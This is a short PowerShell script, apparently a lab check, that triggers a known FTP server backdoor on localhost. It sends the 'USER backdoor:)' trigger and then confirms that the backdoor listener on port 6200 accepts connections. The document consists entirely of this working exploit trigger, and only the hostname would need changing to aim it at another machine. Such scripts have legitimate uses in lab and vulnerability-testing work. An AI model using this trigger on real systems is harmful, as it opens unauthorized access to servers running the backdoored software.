# Test FTP Connection
$client = New-Object System.Net.Sockets.TcpClient
try {
    $client.Connect("localhost", 21)
    $stream = $client.GetStream()
    $reader = New-Object System.IO.StreamReader($stream)
    
    # Read banner
    $banner = $reader.ReadLine()
    Write-Host "FTP Banner: $banner" -ForegroundColor Green
    
    # Send USER command with backdoor trigger
    $writer = New-Object System.IO.StreamWriter($stream)
    $writer.WriteLine("USER backdoor:)")
    $writer.Flush()
    
    $response = $reader.ReadLine()
    Write-Host "USER Response: $response" -ForegroundColor Yellow
    
    # Send PASS
    $writer.WriteLine("PASS test")
    $writer.Flush()
    
    $response = $reader.ReadLine()
    Write-Host "PASS Response: $response" -ForegroundColor Yellow
    
    $writer.Close()
    $reader.Close()
    $stream.Close()
    
    Write-Host "`nNow testing backdoor port 6200..." -ForegroundColor Cyan
    Start-Sleep -Seconds 2
    
    # Test backdoor
    $backdoor = New-Object System.Net.Sockets.TcpClient
    $backdoor.Connect("localhost", 6200)
    Write-Host "Backdoor port is open and accepting connections!" -ForegroundColor Green
    $backdoor.Close()
    
} catch {
    Write-Host "Error: $_" -ForegroundColor Red
} finally {
    $client.Close()
}
